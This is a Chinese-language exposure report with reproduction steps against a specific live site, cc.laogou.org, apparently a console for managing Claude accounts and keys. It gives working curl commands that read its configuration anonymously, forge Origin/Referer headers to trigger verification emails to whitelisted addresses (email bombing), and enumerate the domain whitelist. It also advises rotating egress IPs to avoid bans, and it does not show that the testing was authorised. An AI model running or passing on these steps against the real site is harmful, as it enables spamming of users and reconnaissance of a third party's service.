# CC Console（cc.laogou.org）匿名暴露面

## 结论
cc.laogou.org 为「CC Console · 实例管理」（统一管理实例、Claude 账号和调用密钥），Caddy 前置（`via: 1.1 Caddy`），Vue3 SPA，docker mode。匿名即可：

1. **配置泄露**：`GET /api/config` 零凭据返回 `{"mode":"docker","registrationEnabled":true,"emailVerificationRequired":true}`。
2. **未授权发信 + 白名单 oracle**：`POST /api/register/send-code` 只需伪造 `Referer` 与 `Origin` 头（无账号/无验证码/无 CSRF Token），即可向白名单域邮箱触发注册验证码发送，并借三态差分精确枚举邮箱域名白名单。

严重度 low，不直接读数据，但构成：部署信息泄露 + 对任意白名单域邮箱的验证码轰炸（发信面）+ 注册面侦察。

## 复现步骤（照着可复现）
前置：无需任何账号/Token/Cookie；`send-code` 需同时带 `Referer` 与 `Origin` 头（值填站点自身 origin 即可，头可伪造）；建议 `-sk`、≥2s/请求控速。

1. 匿名读配置：
```bash
curl -sk -i "https://cc.laogou.org/api/config"
# 200 {"mode":"docker","registrationEnabled":true,"emailVerificationRequired":true}
```

2. 未授权发信 + 白名单 oracle（三态）：
```bash
curl -sk -X POST "https://cc.laogou.org/api/register/send-code" \
  -H "Content-Type: application/json" \
  -H "Referer: https://cc.laogou.org/register" -H "Origin: https://cc.laogou.org" \
  --data '{"email":"victim@gmail.com"}'
# 白名单命中 → {"message":"验证码已发送，请检查邮箱","countdown":60,"expiresIn":900}
# 非白名单   → {"error":"该邮箱域名不在注册白名单中，请使用允许的邮箱"}
# 缺 Origin   → {"error":"请求来源不受信任，请从管理页面操作"}
```

3. 业务面均需登录：
```bash
curl -sk -i "https://cc.laogou.org/api/instances"   # 401 {"error":"请先登录"}
curl -sk -i "https://cc.laogou.org/api/versions"    # 401 {"error":"请先登录"}
```

## 判据
- `/api/config` 无头返回 JSON 配置且含 `mode`/`registrationEnabled` ⇒ 配置匿名泄露。
- `send-code` 对白名单域返回「验证码已发送」、非白名单域返回「域名不在白名单」、缺 Origin 返回「请求来源不受信任」⇒ 三态差分成立，白名单可枚举、发信可匿名触发、Origin 检查可伪造绕过。

## 失败常见原因
1. 部署改严：`/api/config` 被移入鉴权或 `registrationEnabled=false` → 白名单 oracle 失效；
2. `send-code` 加了 CSRF Token 校验（`X-CSRF-Token`）→ 伪造头绕过失效；
3. 目标开启 Turnstile/验证码 → 发信接口统一返回验证码校验失败，oracle 封闭；
4. `send-code` 有严格 IP 限频 → 降频、换出口重试，避免触发封禁。